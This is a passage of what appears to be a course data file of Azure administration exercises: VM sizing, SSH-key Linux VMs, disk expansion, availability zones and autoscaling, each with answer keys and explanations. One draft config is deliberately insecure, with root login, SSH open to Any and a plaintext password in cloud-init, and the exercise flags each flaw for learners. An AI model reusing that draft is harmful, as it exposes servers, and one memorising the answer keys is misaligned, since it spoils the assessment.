          "Workload | Average CPU | Peak CPU | Memory in use | Pattern\nWeb shop | 12% of 2 cores | 55% | 3 GiB | Busy 09:00-18:00, almost idle overnight\nOrders database | 25% of 4 cores | 60% | 26 GiB | Steady all day, memory is the limit\nNightly stock report | 90% of 4 cores | 98% | 5 GiB | One hour at night, off the rest of the day",
      },
      {
        id: "sizes",
        title: "Example size list (invented figures, not a price list)",
        kind: "table",
        body:
          "Size | Family | vCPUs | Memory | Note\nStandard_B2s | Burstable | 2 | 4 GiB | Cheap; runs at a low baseline and saves credits\nStandard_D2s_v5 | General purpose | 2 | 8 GiB | Balanced CPU and memory\nStandard_E4s_v5 | Memory optimized | 4 | 32 GiB | More memory for each vCPU\nStandard_F4s_v2 | Compute optimized | 4 | 8 GiB | More CPU for each GiB of memory\nStandard_D32s_v5 | General purpose | 32 | 128 GiB | Very large; the \"biggest so nobody complains\" option",
      },
      {
        id: "vm-list",
        title: "Forgotten test machines found in the dev subscription",
        kind: "log",
        body:
          "NAME            POWER STATE\nvm-test-old-01  VM stopped\nvm-test-old-02  VM deallocated\nvm-test-old-03  VM running\n\nThe first one was shut down from inside Windows by a contractor. Disks are still attached to all three.",
      },
    ],
    parts: [
      {
        id: "web-family",
        kind: "single",
        lesson: 2,
        prompt: "The web shop is quiet overnight and averages 12% CPU. Which size from the list fits it best to start with?",
        options: [
          { id: "b2s", label: "Standard_B2s: burstable, 2 vCPUs and 4 GiB" },
          { id: "e4s", label: "Standard_E4s_v5: memory optimized, 4 vCPUs and 32 GiB" },
          { id: "d32", label: "Standard_D32s_v5: general purpose, 32 vCPUs" },
          { id: "f4s", label: "Standard_F4s_v2: compute optimized, 4 vCPUs and 8 GiB" },
        ],
        answer: "b2s",
        explanation:
          "Lesson 2: a lightly used server with a low average and short peaks suits a burstable size, which saves credits while idle and spends them in bursts. It is cheap, and lesson 5 says you can resize later if measurements show it is too small. A General purpose D2s_v5 would also be reasonable, but the big and specialised sizes waste money.",
      },
      {
        id: "db-family",
        kind: "single",
        lesson: 5,
        prompt: "The orders database uses 26 GiB of memory and only 25% of 4 cores. Which family should it go on?",
        options: [
          { id: "memory", label: "Memory optimized, because memory is the limit" },
          { id: "compute", label: "Compute optimized, because it has the most CPU for each GiB" },
          { id: "burst", label: "Burstable, because the average CPU is low" },
          { id: "gpu", label: "GPU, because it is the fastest" },
        ],
        answer: "memory",
        explanation:
          "Lesson 5: a database is mostly memory and disk, so a memory optimized size such as E4s_v5 gives it room in memory without paying for CPU it does not use. A burstable size would suit a quiet server, but this one is busy and steady all day.",
      },
      {
        id: "batch",
        kind: "single",
        lesson: 5,
        prompt: "The nightly stock report runs hot for one hour and then idles. What is the best way to run it?",
        options: [
          { id: "compute", label: "A compute optimized size, started for the job and deallocated afterwards" },
          { id: "always", label: "The same size as the database, left running all day" },
          { id: "burst", label: "A burstable size, so it can spend credits for the whole hour" },
          { id: "stopped", label: "Shut it down from inside the operating system after the job" },
        ],
        answer: "compute",
        explanation:
          "Lesson 5: a batch job is CPU for a short time, so a compute optimized size, run on a schedule and deallocated afterwards, means you pay for about one hour a day. A burstable size runs out of credits under steady 90% load, and (lesson 4) shutting down from inside the operating system still bills compute.",
      },
      {
        id: "table",
        kind: "table",
        lesson: 2,
        prompt: "Complete the sizing table: pick the family for each workload.",
        columns: ["Family"],
        rows: [
          { id: "web", label: "Web shop", cells: [{ id: "web-fam", column: "Family" }] },
          { id: "db", label: "Orders database", cells: [{ id: "db-fam", column: "Family" }] },
          { id: "batch", label: "Nightly stock report", cells: [{ id: "batch-fam", column: "Family" }] },
        ],
        options: [
          { id: "burst", label: "Burstable (B)" },
          { id: "mem", label: "Memory optimized (E)" },
          { id: "comp", label: "Compute optimized (F)" },
          { id: "gpu", label: "GPU (N)" },
        ],
        answer: { "web-fam": "burst", "db-fam": "mem", "batch-fam": "comp" },
        explanation:
          "Lessons 2 and 5: light and idle servers go on burstable sizes, databases on memory optimized, batch work on compute optimized. Nothing here needs a graphics processor.",
      },
      {
        id: "states",
        kind: "table",
        lesson: 4,
        prompt: "For each forgotten test machine, say what is still billed.",
        columns: ["Still billed"],
        rows: [
          { id: "old1", label: "vm-test-old-01 (VM stopped, shut down inside Windows)", cells: [{ id: "old1-bill", column: "Still billed" }] },
          { id: "old2", label: "vm-test-old-02 (VM deallocated)", cells: [{ id: "old2-bill", column: "Still billed" }] },
          { id: "old3", label: "vm-test-old-03 (VM running)", cells: [{ id: "old3-bill", column: "Still billed" }] },
        ],
        options: [
          { id: "compute-disks", label: "Compute and disks" },
          { id: "disks", label: "Disks only" },
          { id: "nothing", label: "Nothing" },
        ],
        answer: { "old1-bill": "compute-disks", "old2-bill": "disks", "old3-bill": "compute-disks" },
        explanation:
          "Lesson 4: Stopped from inside the operating system still holds the compute hardware, so compute keeps billing. Stopped (deallocated) releases it, but disks bill in every state until they are deleted.",
      },
      {
        id: "oversize",
        kind: "multi",
        lesson: 5,
        prompt: "Finance wants the biggest size \"so nobody complains\". Which are real problems with that idea?",
        options: [
          { id: "waste", label: "The money is wasted every hour of every month" },
          { id: "hide", label: "Over-sizing hides problems that measurements would show" },
          { id: "fix", label: "It is hard to fix, because a VM can never be resized" },
          { id: "unmeasured", label: "It is a guess, not sized from measurements of a similar system" },
          { id: "quota", label: "A new subscription may not have the vCPU quota for a very large size" },
        ],
        answer: ["waste", "hide", "unmeasured", "quota"],
        explanation:
          "Lessons 2 and 5: over-sizing wastes money continuously, hides problems and is a guess; a big request can also fail on quota. It is not hard to fix, though: a VM can be resized (with a restart), so starting modestly, measuring and adjusting is the safer approach.",
      },
      {
        id: "record",
        kind: "multi",
        lesson: 5,
        prompt: "Which items belong in the sizing record you give Tom?",
        options: [
          { id: "need", label: "CPU and memory each workload needs, from measurements" },
          { id: "size", label: "The chosen size for each workload" },
          { id: "cost", label: "The monthly cost from the pricing calculator, with region, operating system and date" },
          { id: "reason", label: "A one-sentence reason for each choice" },
          { id: "guarantee", label: "A promise that the bill will never change" },
        ],
        answer: ["need", "size", "cost", "reason"],
        explanation:
          "Lesson 5: a good sizing record has one row per workload with the need, the size, the cost with its region, operating system and date, and the reason. Prices change, so the cost is an estimate, never a guarantee.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "deploying-linux-virtual-machines",
    slug: "launch-a-linux-vm-with-ssh-keys",
    ticket: {
      id: "REQ-3020",
      title: "Launch a Linux VM with SSH Keys",
      priority: "Normal",
      from: "Jamal Okafor, Developer",
      request:
        "I need an Ubuntu server for testing, and I want to log in with my key rather than a password. The first draft of the deployment is below. Please review it and tell me what to change before anyone builds it.",
      requirements: [
        "Use the evidence on this page: Jamal's note, the draft deployment settings and the cloud-init file.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
        "The company is fictional and every address is a private or documentation address.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Jamal's note",
        kind: "email",
        body:
          "Subject: Test server\n\nHi,\nI need a small Ubuntu server for a week of testing. I will log in from my Windows laptop. I want key-based login only, no passwords, and it should have nginx installed so I can test a page. Please tag it to my cost centre, DEV-210, so finance can charge it. I also use the test server for a database password, which I will put in the setup file so it starts ready.\nThanks, Jamal",
      },
      {
        id: "draft",
        title: "Draft deployment settings",
        kind: "table",
        body:
          "Setting | Draft value\nName | vm-dev-test-weu-001\nImage | Ubuntu 18.04 LTS from an unknown marketplace publisher\nAdmin username | root\nAuthentication | Password\nPublic IP address | Yes (created by default)\nInbound rule | SSH 22 from Any\nCustom data | cloud-init.yaml (below)\nTags | None",
      },
      {
        id: "cloudinit",
        title: "Draft cloud-init.yaml",
        kind: "log",
        body:
          "package_update: true\npackages:\n  - nginx\nwrite_files:\n  - path: /var/www/html/index.html\n    content: |\n      Dev test server.\n  - path: /etc/app/db.conf\n    content: |\n      password=Winter2026!",
      },
    ],
    parts: [
      {
        id: "fixes",
        kind: "multi",
        lesson: 1,
        prompt: "Which settings in the draft must be changed before the server is built?",
        options: [
          { id: "image", label: "The image: it is old and comes from an unknown publisher" },
          { id: "user", label: "The admin username: root is not allowed as the Azure administrator name" },
          { id: "tags", label: "The tags: there are none, so nobody is charged for the cost" },
          { id: "name", label: "The name, because it contains weu" },
          { id: "ssh", label: "The public IP and the SSH rule open to Any" },
        ],
        answer: ["image", "user", "tags", "ssh"],
        explanation:
          "Lesson 1: use a supported LTS image from a trusted publisher such as Canonical, pick an allowed administrator name, add tags at creation and avoid an SSH port open to the world. The name follows the naming convention, so it is fine.",
      },
      {
        id: "image",
        kind: "single",
        lesson: 1,
        prompt: "Which image should replace the old one?",
        options: [
          { id: "a", label: "Canonical:ubuntu-24_04-lts:server:latest" },
          { id: "b", label: "Ubuntu 14.04, because it is the smallest" },
          { id: "c", label: "An image from the first unknown publisher in the search results" },
          { id: "d", label: "Windows Server, because the laptop runs Windows" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: an image is identified by publisher, offer, SKU and version. Canonical publishes the Ubuntu LTS offer, and latest picks the newest build of that SKU when the VM is created.",
      },
      {
        id: "auth",
        kind: "single",
        lesson: 2,
        prompt: "Jamal wants key-based login only. What should the authentication type be, and why?",
        options: [
          { id: "a", label: "SSH public key: the private key stays on his laptop and the server refuses password logins" },
          { id: "b", label: "Password, with a long password, because keys are harder to use" },
          { id: "c", label: "SSH key, but send the private key to the server so it can check it" },
          { id: "d", label: "Password, then switch to a key after the test" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: the public key goes on the server and the private key never crosses the network. Choosing SSH key authentication in Azure turns password login off for SSH.",
      },
      {
        id: "key-steps",
        kind: "order",
        lesson: 2,
        prompt: "Put the steps of setting up Jamal's key in a sensible order.",
        items: [
          { id: "connect", label: "Connect with ssh -i using the private key and check the host key fingerprint" },
          { id: "create", label: "Create the VM with --ssh-key-values pointing at the public key file" },
          { id: "gen", label: "On his laptop, create a key pair with ssh-keygen and a passphrase" },
          { id: "verify", label: "On the server, check that sshd reports PasswordAuthentication no" },
        ],
        answer: ["gen", "create", "connect", "verify"],
        explanation:
          "Lesson 2: generate the pair and keep the private key, give Azure only the .pub file, connect and accept the host key once, then confirm on the server that passwords are refused.",
      },
      {
        id: "secret",
        kind: "single",
        lesson: 3,
        prompt: "The draft cloud-init.yaml has two problems. Which answer names them both?",
        options: [
          { id: "a", label: "The first line #cloud-config is missing, and a password is written into custom data" },
          { id: "b", label: "It installs nginx, and it writes a web page" },
          { id: "c", label: "It uses YAML, and it runs only on first boot" },
          { id: "d", label: "It updates the package list, and it is stored as text" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a cloud-config file must start with the exact line #cloud-config or it is ignored, and custom data is not a safe place for secrets. Keep the password in a key vault and give the VM a managed identity.",
      },
      {
        id: "patch",
        kind: "table",
        lesson: 4,
        prompt: "For each statement about users and updates on the server, say whether it is true.",
        columns: ["True or false"],
        rows: [
          { id: "upd", label: "apt update refreshes the package list and apt upgrade installs the updates", cells: [{ id: "upd-tf", column: "True or false" }] },
          { id: "shared", label: "A shared account for the team is fine because it saves time", cells: [{ id: "shared-tf", column: "True or false" }] },
          { id: "reboot", label: "If /var/run/reboot-required exists, an update is waiting for a restart", cells: [{ id: "reboot-tf", column: "True or false" }] },
        ],
        options: [
          { id: "true", label: "True" },
          { id: "false", label: "False" },
          { id: "root", label: "True only for the root account" },
        ],
        answer: { "upd-tf": "true", "shared-tf": "false", "reboot-tf": "true" },
        explanation:
          "Lesson 4: update refreshes the list and upgrade installs it. Give each person their own account so sudo logs show who did what, and check for the reboot-required file after kernel updates.",
      },
      {
        id: "connect",
        kind: "single",
        lesson: 5,
        prompt: "Jamal reports: \"ssh times out.\" What do you check first from his Windows laptop?",
        options: [
          { id: "a", label: "Test-NetConnection to the server on port 22, then the NSG rule for his address" },
          { id: "b", label: "Turn password login back on so he can try again" },
          { id: "c", label: "Open port 22 to Any so nothing can block him" },
          { id: "d", label: "Send his private key to you so you can test it" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: test that port 22 is reachable before blaming the key. A timeout points to the route or the NSG, not the key; allow 22 from his address only, or use Bastion or a VPN.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "vm-storage-disks-and-images",
    slug: "add-disk-space-to-a-vm",
    ticket: {
      id: "INC-3021",
      title: "Add Disk Space to a VM",
      priority: "High",
      from: "Daniel Reyes, Finance Analyst",
      request:
        "The reporting server says the data drive is 95% full. Reports will stop soon. Below is what we know. Please plan the fix so that no data is lost, and tell me what to do in what order.",
      requirements: [
        "Use the evidence on this page: Daniel's note, the disk list and the volume check from inside the VM.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
        "The company is fictional and every address is a private or documentation address.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Daniel's note",
        kind: "email",
        body:
          "Subject: Reports drive almost full\n\nHi,\nThe monthly reports are written to the E: drive on vm-reports-weu-001, and it now shows 95% full. The reports run overnight, so we have a day or two at most. Nobody can lose a report, so please be careful. We cannot have the server down during the working day.\nThanks, Daniel",
      },
      {
        id: "disks",
        title: "Disks in rg-prod-reports",
        kind: "table",
        body:
          "Name | Size (GiB) | Type | Attached to | LUN\ndisk-reports-os | 128 | Premium SSD (Premium_LRS) | vm-reports-weu-001 | OS\ndisk-reports-data1 | 128 | Premium SSD (Premium_LRS) | vm-reports-weu-001 | 0\ndisk-old-test-data | 64 | Standard HDD | not attached | none",
      },
      {
        id: "volumes",
        title: "Get-Volume output from inside the VM",
        kind: "log",
        body:
          "DriveLetter FileSystemLabel SizeGB FreeGB\nC           Windows         127.0   71.4\nE           ReportsData     127.9    6.1",
      },
    ],
    parts: [
      {
        id: "which-disk",
        kind: "single",
        lesson: 1,
        prompt: "Which disk is full, and how do you know it is the one to change?",
        options: [
          { id: "a", label: "disk-reports-data1: it is the data disk at LUN 0 and matches the 128 GiB E: volume that is nearly full" },
          { id: "b", label: "disk-reports-os, because it has the same size" },
          { id: "c", label: "disk-old-test-data, because it is the cheapest to change" },
          { id: "d", label: "The temporary disk, because it is fast" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: keep application data on a data disk, and use the LUN and the size to match the Azure disk to the volume the operating system shows. The OS disk and the unattached disk are not involved.",
      },
      {
        id: "first-step",
        kind: "single",
        lesson: 3,
        prompt: "What must happen before anyone changes the disk?",
        options: [
          { id: "a", label: "Take a snapshot of disk-reports-data1, tagged with the owner, the ticket and a delete-after date" },
          { id: "b", label: "Shrink the disk first so the change is smaller" },
          { id: "c", label: "Delete disk-old-test-data to free space on E:" },
          { id: "d", label: "Nothing: growing a disk never loses data" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a snapshot is the fastest way to protect a disk before a risky change. Tag it with an owner, the ticket and a review date so it does not keep billing forever. A disk cannot be shrunk, and an unrelated disk holds no space for E:.",
      },
      {
        id: "snap-facts",
        kind: "multi",
        lesson: 3,
        prompt: "Which statements about the snapshot are true?",
        options: [
          { id: "one", label: "It copies one disk, so it covers disk-reports-data1 only" },
          { id: "incr", label: "An incremental snapshot stores only the changes since the last snapshot of that disk" },
          { id: "crash", label: "A snapshot of a running VM is crash-consistent, like the machine losing power" },
          { id: "backup", label: "It replaces the backup, so the backup can be turned off" },
          { id: "roll", label: "To restore, you roll the disk back in place with one click" },
        ],
        answer: ["one", "incr", "crash"],
        explanation:
          "Lesson 3: a snapshot copies one disk, can be incremental and is crash-consistent when the VM is running. It is not a backup strategy, and you never roll a disk back in place: you create a new disk from the snapshot.",
      },
      {
        id: "resize",
        kind: "single",
        lesson: 2,
        prompt: "Which command makes the data disk bigger, ready for 256 GiB of data?",
        options: [
          { id: "a", label: "az disk update --resource-group rg-prod-reports --name disk-reports-data1 --size-gb 256" },
          { id: "b", label: "az disk update --resource-group rg-prod-reports --name disk-reports-data1 --size-gb 64" },
          { id: "c", label: "az snapshot create --name disk-reports-data1 --size-gb 256" },
          { id: "d", label: "Format-Volume -DriveLetter E -FileSystem NTFS" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: az disk update with a larger --size-gb expands the managed disk. A disk can only grow, and Format-Volume would erase the reports on E:.",
      },
      {
        id: "downtime",
        kind: "table",
        lesson: 2,
        prompt: "For each statement about the resize, say whether it is true.",
        columns: ["True or false"],
        rows: [
          { id: "auto", label: "After the disk is expanded, the E: partition grows by itself", cells: [{ id: "auto-tf", column: "True or false" }] },
          { id: "dealloc", label: "If Azure refuses to expand the disk while the VM runs, you deallocate the VM, resize, then start it, which is downtime to schedule", cells: [{ id: "dealloc-tf", column: "True or false" }] },
          { id: "shrink", label: "If 256 GiB turns out to be too much, the disk can be shrunk afterwards", cells: [{ id: "shrink-tf", column: "True or false" }] },
        ],
        options: [
          { id: "true", label: "True" },
          { id: "false", label: "False" },
          { id: "root", label: "True only for Linux" },
        ],
        answer: { "auto-tf": "false", "dealloc-tf": "true", "shrink-tf": "false" },
        explanation:
          "Lesson 2: expanding the disk does not extend the partition, many disks can be expanded while running but some need a deallocated VM, and a managed disk can never be shrunk. Daniel cannot have downtime in working hours, so try the running resize first and schedule it out of hours if Azure refuses.",
      },
      {
        id: "steps",
        kind: "order",
        lesson: 2,
        prompt: "Put the steps of the fix in a safe order.",
        items: [
          { id: "extend", label: "Inside Windows, extend the E: partition into the new space with Resize-Partition" },
          { id: "record", label: "Record the change in the ticket: what was done, when, and the snapshot name" },
          { id: "snap", label: "Take the snapshot of disk-reports-data1" },
          { id: "expand", label: "Expand the managed disk with az disk update" },
          { id: "check", label: "Check Get-Volume: E: should show the new size and plenty of free space" },
        ],
        answer: ["snap", "expand", "extend", "check", "record"],
        explanation:
          "Lesson 2 and Lesson 3: protect the data with a snapshot, grow the disk in Azure, then extend the volume in the OS, check the result and write it up. Stopping after the second step leaves a bigger disk and the same full drive.",
      },
      {
        id: "cleanup",
        kind: "single",
        lesson: 3,
        prompt: "Two weeks later Daniel confirms the reports are running well. What happens to the snapshot?",
        options: [
          { id: "a", label: "Delete it once the change is signed off, as the delete-after tag says, because snapshots keep billing until they are deleted" },
          { id: "b", label: "Keep it forever in case it is needed one day" },
          { id: "c", label: "Delete it straight after resizing, before anyone has checked the reports" },
          { id: "d", label: "Copy it into the OS disk" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a snapshot is a safety net for the change, not a long-term store. Delete it after the change is confirmed, never before, and let the delete-after tag and the owner tag make that easy.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "availability-sets-zones-and-scale-sets",
    slug: "remove-the-single-point-of-failure",
    ticket: {
      id: "CHG-3022",
      title: "Remove the Single Point of Failure",
      priority: "High",
      from: "Olivia Grant, Head of E-commerce",
      request:
        "The shop went down for two hours when one server was restarted. It must not happen again. Below is what we run today and what the extra servers would cost. Please redesign it, tell me what availability to expect and what it will cost.",
      requirements: [
        "Use the evidence on this page: Olivia's note, the VM list and the price sheet.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
        "The company is fictional. The prices are illustrative figures for this exercise, not real Azure prices.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Olivia's note",
        kind: "email",
        body:
          "Subject: Shop outage on Tuesday\n\nHi,\nOn Tuesday a server restart took the shop offline for two hours, in the middle of a sale. We can afford a short blip but not another outage like that. If surviving a whole data centre problem is affordable, we want it. Please tell me the SLA we will have, in plain words, and the extra monthly cost before you start.\nThanks, Olivia",
      },
      {
        id: "vms",
        title: "az vm list for rg-prod-shop (region westeurope)",
        kind: "table",
        body:
          "Name | Role | Size | Zones | Availability set | OS disk\nvm-shop-web-001 | Web and app | Standard_D2s_v5 | none | none | Premium SSD\nvm-shop-db-001 | Database | Standard_D4s_v5 | none | none | Premium SSD\n\nNo load balancer exists. Customers reach the shop through one public IP address on vm-shop-web-001. az vm list-skus shows Standard_D2s_v5 is available in zones 1, 2 and 3 in westeurope.",
      },
      {
        id: "prices",
        title: "Illustrative monthly price sheet",
        kind: "table",
        body:
          "Item | Monthly cost\nOne Standard_D2s_v5 web VM with a Premium SSD disk | 70\nStandard load balancer | 18\nAvailability set | 0\nAvailability zones | 0\nCost of one hour of shop downtime during a sale (lost sales) | 4000",
      },
    ],
    parts: [
      {
        id: "spofs",
        kind: "multi",
        lesson: 1,
        prompt: "Which are single points of failure in the shop today? Choose all that apply.",
        options: [
          { id: "web", label: "vm-shop-web-001: one VM runs the whole web and app tier" },
          { id: "db", label: "vm-shop-db-001: one VM holds the only copy of the database server" },
          { id: "lb", label: "There is no load balancer, so all traffic goes to one VM through one public IP" },
          { id: "rg", label: "The resource group name rg-prod-shop" },
          { id: "sla", label: "The 99.9% figure on the SLA page" },
        ],
        answer: ["web", "db", "lb"],
        explanation:
          "Lesson 1: a single point of failure is any one component whose failure stops the service. The web VM, the database VM and the single route in are all it. A resource group name and an SLA figure are not components that can fail. Fixing only the web tier would leave the database as the next weak link, so tell Olivia about it.",
      },
      {
        id: "choice",
        kind: "single",
        lesson: 3,
        prompt: "Olivia would like to survive a data centre problem if it is affordable. What do you propose for the web tier?",
        options: [
          { id: "a", label: "Two VMs, one in zone 1 and one in zone 2 of westeurope, behind a Standard load balancer" },
          { id: "b", label: "Two VMs in one availability set in one data centre, behind a load balancer" },
          { id: "c", label: "One larger VM so it is less likely to fail" },
          { id: "d", label: "Two VMs in zone 1, so they are close together and fast" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: the region supports zones, and zones give the strongest protection because each is a separate location with its own power and cooling. An availability set protects against a rack failure and maintenance, but all its VMs are in one data centre. One bigger VM is still one VM, and two VMs in the same zone are not zone resilient. Zones cost nothing extra, only the second VM and the load balancer.",
      },
      {
        id: "facts",
        kind: "table",
        lesson: 2,
        prompt: "Before you start, say whether each statement is true.",
        columns: ["True or false"],
        rows: [
          { id: "recreate", label: "A VM's zone is chosen when it is created, so moving it means recreating it, for example from a snapshot", cells: [{ id: "recreate-tf", column: "True or false" }] },
          { id: "addset", label: "You can add the existing vm-shop-web-001 to an availability set afterwards", cells: [{ id: "addset-tf", column: "True or false" }] },
          { id: "both", label: "A VM can be in an availability zone and an availability set at the same time", cells: [{ id: "both-tf", column: "True or false" }] },
        ],
        options: [
          { id: "true", label: "True" },
          { id: "false", label: "False" },
          { id: "root", label: "True only for Linux" },
        ],
        answer: { "recreate-tf": "true", "addset-tf": "false", "both-tf": "false" },
        explanation:
          "Lesson 2 and Lesson 3: both the availability set and the zone are chosen when the VM is created, a VM is in a zone or in a set, not both, and changing either means recreating the VM. Take a snapshot of the old VM's disk first so nothing is lost.",
      },
      {
        id: "steps",
        kind: "order",
        lesson: 3,
        prompt: "Put the build in a sensible order.",
        items: [
          { id: "test", label: "Stop one web VM and confirm the shop stays up" },
          { id: "skus", label: "Check that the VM size supports zones in westeurope with az vm list-skus" },
          { id: "vms", label: "Create vm-shop-web-01 in zone 1 and vm-shop-web-02 in zone 2 with the same image and setup" },
          { id: "lb", label: "Create the Standard load balancer and a health probe, and add both VMs to it" },
          { id: "record", label: "Record the design, the SLA and the extra cost in the change ticket" },
        ],
        answer: ["skus", "vms", "lb", "test", "record"],
        explanation:
          "Lesson 3: check the region and size support zones before the design is approved, create the zonal VMs, put them behind a load balancer with a health probe, then test by stopping one VM, because an untested design is only a hope. Write it up last.",
      },
      {
        id: "slas",
        kind: "table",
        lesson: 5,
        prompt: "Match each design to the VM SLA Microsoft publishes for it.",
        columns: ["VM SLA"],
        rows: [
          { id: "single", label: "One VM using Premium SSD for all disks (today)", cells: [{ id: "single-sla", column: "VM SLA" }] },
          { id: "set", label: "Two or more VMs in an availability set", cells: [{ id: "set-sla", column: "VM SLA" }] },
          { id: "zones", label: "Two or more VMs across two or more zones", cells: [{ id: "zones-sla", column: "VM SLA" }] },
        ],
        options: [
          { id: "999", label: "99.9%" },
          { id: "9995", label: "99.95%" },
          { id: "9999", label: "99.99%" },
          { id: "100", label: "100%" },
        ],
        answer: { "single-sla": "999", "set-sla": "9995", "zones-sla": "9999" },
        explanation:
          "Lesson 5: the published VM SLA rises with the design: 99.9% for one premium-disk VM, 99.95% for an availability set and 99.99% for zones. No SLA is 100%, and the higher figures only apply if you build the design as the provider requires, so check the current SLA page before you quote them.",
      },
      {
        id: "words",
        kind: "single",
        lesson: 5,
        prompt: "How should the SLA be put to Olivia in the ticket?",
        options: [
          { id: "a", label: "The web tier will be covered by a 99.99% VM SLA, about 53 minutes of downtime a year, but the single database VM is still a weak link and a bad deployment is not covered." },
          { id: "b", label: "The shop will be up 99.99% of the time, guaranteed." },
          { id: "c", label: "The shop can never go down again." },
          { id: "d", label: "The SLA gives us back the sales we lose in an outage." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: an SLA is the minimum the provider promises, not a forecast, and its remedy is a service credit on the bill, not lost sales. 99.99% over a year allows about 53 minutes. A chain is as weak as its weakest part, so name the database and say what the SLA does not cover, such as your own mistakes.",
      },
      {
        id: "cost",
        kind: "single",
        lesson: 5,
        prompt: "Using the price sheet, what is the extra monthly cost of the zone design for the web tier, and is it worth it?",
        options: [
          { id: "a", label: "88 a month (one extra VM at 70 plus the load balancer at 18), small next to 4000 for one hour of downtime during a sale" },
          { id: "b", label: "70 a month, because the load balancer is free" },
          { id: "c", label: "0 a month, because zones cost nothing" },
          { id: "d", label: "176 a month, because both VMs and the load balancer are new" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: show the extra cost next to the better SLA. Zones themselves are free, and the existing VM stays, so the extra is the second VM (70) plus the load balancer (18), which is 88. One avoided hour of downtime pays for years of it. Quote it as extra, not as the new total, and check current prices before you commit.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "autoscaling-and-elasticity",
    slug: "handle-the-sale-day-traffic",
    ticket: {
      id: "REQ-3023",
      title: "Handle the Sale-Day Traffic",
      priority: "High",
      from: "Olivia Grant, Head of E-commerce",
      request:
        "Black Friday is coming and last year we crashed at 9am. But I do not want to pay for lots of servers all year. Please set up autoscaling so capacity follows demand, and tell me how you will test it before the day.",
      requirements: [
        "Use the evidence on this page: Olivia's note, the scale set details and the price sheet.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
        "The company is fictional. The prices are illustrative figures for this exercise, not real Azure prices.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Olivia's note",
        kind: "email",
        body:
          "Subject: Sale day\n\nHi,\nLast year at 9am the shop crashed and stayed down for an hour. Traffic is normally quiet, but on sale day it climbs fast from 9am and stays high until about 6pm. I do not want to pay for sale-day servers all year, and I do not want a surprise bill if something goes wrong. Please tell me what you will set up and what you tested.\nThanks, Olivia",
      },
      {
        id: "vmss",
        title: "Scale set vmss-shop-web (rg-prod-shop, westeurope)",
        kind: "table",
        body:
          "Item | Value\nInstances today | 2 (fixed, no autoscale setting)\nSize | Standard_D2s_v5\nInstances | Stateless: sessions and carts are in the database, uploads are in storage\nHealth probe | Passes about 4 minutes after an instance is created\nLast year's crash | Average CPU at 95% on both instances from 9:05am\nvCPU quota used | 4 of 40 in westeurope",
      },
      {
        id: "prices",
        title: "Illustrative monthly price sheet",
        kind: "table",
        body:
          "Item | Cost\nOne Standard_D2s_v5 instance running all month | 70\nOne instance for one hour | 0.10\nAutoscale setting | 0\nCost of one hour of shop downtime during a sale (lost sales) | 4000",
      },
    ],
    parts: [
      {
        id: "direction",
        kind: "single",
        lesson: 1,
        prompt: "Which way should capacity grow when the sale starts?",
        options: [
          { id: "a", label: "Scale out: add more instances of the same size behind the load balancer" },
          { id: "b", label: "Scale up: resize both instances to a bigger size and restart them" },
          { id: "c", label: "Buy one very large server and remove the scale set" },
          { id: "d", label: "Do nothing; the cloud adds capacity by itself" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: scaling out suits automation and adds redundancy, and these instances are stateless, so any of them can serve any request. Scaling up needs a restart and has a ceiling, and one big server is still a single point of failure. Capacity is not added unless an autoscale setting is created.",
      },
      {
        id: "metric",
        kind: "single",
        lesson: 1,
        prompt: "Which metric should the first rule watch, given last year's crash?",
        options: [
          { id: "a", label: "Average CPU percentage across the scale set, because CPU hit 95% when the shop crashed" },
          { id: "b", label: "Disk free space, because disks fill up over time" },
          { id: "c", label: "The number of resource groups in the subscription" },
          { id: "d", label: "The monthly bill, checked each morning" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: choose the metric that matches the bottleneck. CPU moved with load last year, so a CPU rule will fire when it matters. A metric that does not move with load gives a rule that never fires. CPU is a host-level metric, so it needs no extra agent.",
      },
      {
        id: "limits",
        kind: "table",
        lesson: 2,
        prompt: "Choose the right setting for each limit.",
        columns: ["Setting"],
        rows: [
          { id: "min", label: "Minimum instances", cells: [{ id: "min-v", column: "Setting" }] },
          { id: "max", label: "Maximum instances", cells: [{ id: "max-v", column: "Setting" }] },
          { id: "out", label: "Scale-out rule (average over 10 minutes)", cells: [{ id: "out-v", column: "Setting" }] },
          { id: "in", label: "Scale-in rule (average over 10 minutes)", cells: [{ id: "in-v", column: "Setting" }] },
        ],
        options: [
          { id: "two", label: "2, to keep redundancy overnight" },
          { id: "one", label: "1, to save the most money" },
          { id: "ten", label: "10, to cap the bill and stay inside the quota" },
          { id: "none", label: "No limit, so the sale can never be refused" },
          { id: "o70", label: "CPU above 70%: add 2 instances" },
          { id: "i30", label: "CPU below 30%: remove 1 instance" },
          { id: "o70i", label: "CPU above 70%: remove 1 instance" },
          { id: "i65", label: "CPU below 65%: remove 1 instance" },
        ],
        answer: { "min-v": "two", "max-v": "ten", "out-v": "o70", "in-v": "i30" },
        explanation:
          "Lesson 2: the minimum of two keeps redundancy from Module 22, and a maximum caps the bill if a bug or an attack drives load. Ten instances needs 20 vCPUs, well inside the quota of 40. Scale out in larger steps than you scale in, and leave a wide gap between the thresholds: 70 and 30 do not flap, while 70 and 65 would add an instance and then remove it again.",
      },
      {
        id: "pair",
        kind: "multi",
        lesson: 2,
